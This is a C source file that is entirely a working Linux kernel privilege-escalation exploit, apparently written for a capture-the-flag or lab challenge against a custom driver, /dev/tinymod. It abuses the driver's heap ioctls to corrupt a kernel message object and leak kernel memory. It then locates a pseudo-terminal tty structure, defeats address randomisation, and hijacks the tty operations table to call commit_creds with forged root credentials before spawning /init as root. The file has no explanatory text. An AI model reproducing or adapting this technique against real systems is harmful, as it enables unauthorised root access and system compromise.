#define O_RDWR 2
#define O_NOCTTY 0400

#define CMD_ALLOC 0x40107600
#define CMD_FREE  0x40107601
#define CMD_WRITE 0x40107603

#define CHUNK_SIZE 0x400
#define MSG_SIZE   0x3d0
#define LEAK_SIZE  0xfd0
#define DUMMY_LIST 0xfffffe0000002000UL
#define MARKER     0x4141414142424242UL

#define PTM_OPS      0x8345e0UL
#define COMMIT_CREDS 0x4aee7UL
#define ROOT_USER    0xa1fa80UL
#define INIT_USER_NS 0xa1fb20UL
#define INIT_UCOUNTS 0xa20d00UL
#define INIT_GROUPS  0xa20568UL

struct req {
    unsigned int idx;
    unsigned int size;
    void *buf;
};

static unsigned char msgbuf[0x400];
static unsigned char recvbuf[0x2000];
static unsigned char writebuf[0x400];

int open(const char *path, int flags, int mode);
long ioctl(int fd, unsigned long cmd, void *arg);
int msgget(int key, int flags);
long msgsnd(int qid, const void *msg, unsigned long size, int flags);
long msgrcv(int qid, void *msg, unsigned long size, long type, int flags);
int execve(const char *pathname, char *const argv[], char *const envp[]);
int setresuid(unsigned int ruid, unsigned int euid, unsigned int suid);

static void put64(unsigned char *p, unsigned long v) {
    for (int i = 0; i < 8; i++) p[i] = (v >> (i * 8)) & 0xff;
}

static unsigned long get64(const unsigned char *p) {
    unsigned long v = 0;
    for (int i = 0; i < 8; i++) v |= (unsigned long)p[i] << (i * 8);
    return v;
}

static unsigned int get32(const unsigned char *p) {
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) |
           ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}

static long dev_alloc(int fd, int idx) {
    struct req r = { idx, CHUNK_SIZE, 0 };
    return ioctl(fd, CMD_ALLOC, &r);
}

static long dev_free(int fd, int idx) {
    struct req r = { idx, 0, 0 };
    return ioctl(fd, CMD_FREE, &r);
}

static long dev_write(int fd, int idx, void *buf, unsigned int size) {
    struct req r = { idx, size, buf };
    return ioctl(fd, CMD_WRITE, &r);
}

static int try_exploit(int fd, int a, int b, int c) {
    unsigned long m1 = 0, tty = 0, kbase = 0;
    unsigned char *p;

    dev_free(fd, c);
    dev_free(fd, b);
    dev_free(fd, a);

    int qid = msgget(0, 0x3b6);
    put64(msgbuf, 1);
    msgsnd(qid, msgbuf, MSG_SIZE, 0);
    put64(msgbuf, MARKER);
    msgsnd(qid, msgbuf, MSG_SIZE, 0);

    int ptmx = open("/dev/ptmx", O_RDWR | O_NOCTTY, 0);

    put64(writebuf + 0x00, DUMMY_LIST);
    put64(writebuf + 0x08, DUMMY_LIST);
    put64(writebuf + 0x10, 1);
    put64(writebuf + 0x18, LEAK_SIZE);
    put64(writebuf + 0x20, 0);
    put64(writebuf + 0x28, 0);
    dev_write(fd, a, writebuf, 0x30);

    msgrcv(qid, recvbuf, LEAK_SIZE, 0, 0);

    p = recvbuf + 8;
    for (unsigned long off = 8; off + 8 <= LEAK_SIZE; off += 8) {
        if (get64(p + off) == MARKER) {
            m1 = get64(p + off - 8);
            break;
        }
    }
    if (!m1) return -1;

    for (unsigned long off = 0; off + 0x20 <= LEAK_SIZE; off += 8) {
        if (get32(p + off) != 0x5401) continue;
        unsigned long cand = m1 + 0x30 + off;
        if ((cand & 0x3ff) != 0) continue;
        unsigned long ops = get64(p + off + 0x18);
        if (ops < 0xffffffff80000000UL || ops > 0xffffffffc0000000UL) continue;
        unsigned long base = ops - PTM_OPS;
        if ((base & 0x1fffff) != 0) continue;
        if (base < 0xffffffff80000000UL || base > 0xffffffffc0000000UL) continue;
        tty = cand;
        kbase = base;
        break;
    }
    if (!tty) return -1;

    for (unsigned long i = 0; i < sizeof(writebuf); i++) writebuf[i] = 0;
    put64(writebuf + 0x00, 0x0000000100005401UL);
    put64(writebuf + 0x10, tty + 0x380);
    put64(writebuf + 0x18, tty + 0x2a0);
    put64(writebuf + 0x2c, ~0UL);
    put64(writebuf + 0x34, ~0UL);
    put64(writebuf + 0x3c, ~0UL);
    put64(writebuf + 0x44, ~0UL);
    put64(writebuf + 0x4c, ~0UL);
    put64(writebuf + 0x58, kbase + ROOT_USER);
    put64(writebuf + 0x60, kbase + INIT_USER_NS);
    put64(writebuf + 0x68, kbase + INIT_UCOUNTS);
    put64(writebuf + 0x70, kbase + INIT_GROUPS);
    put64(writebuf + 0x300, kbase + COMMIT_CREDS);
    dev_write(fd, c, writebuf, sizeof(writebuf));

    ioctl(ptmx, 0xdeadbeef, 0);
    setresuid(0, 0, 0);
    char *argv[] = { "/init", 0 };
    execve("/init", argv, 0);
    return 0;
}

int main(void) {
    int fd = open("/dev/tinymod", O_RDWR, 0);
    open("/dev/ptmx", O_RDWR | O_NOCTTY, 0);

    for (int i = 0; i < 16; i++) dev_alloc(fd, i);

    static const int triples[][3] = {
        {13, 14, 15},
        {10, 11, 12},
        {7, 8, 9},
        {4, 5, 6},
        {1, 2, 3},
    };
    for (unsigned int i = 0; i < sizeof(triples) / sizeof(triples[0]); i++) {
        if (try_exploit(fd, triples[i][0], triples[i][1], triples[i][2]) == 0)
            break;
    }
    return 0;
}
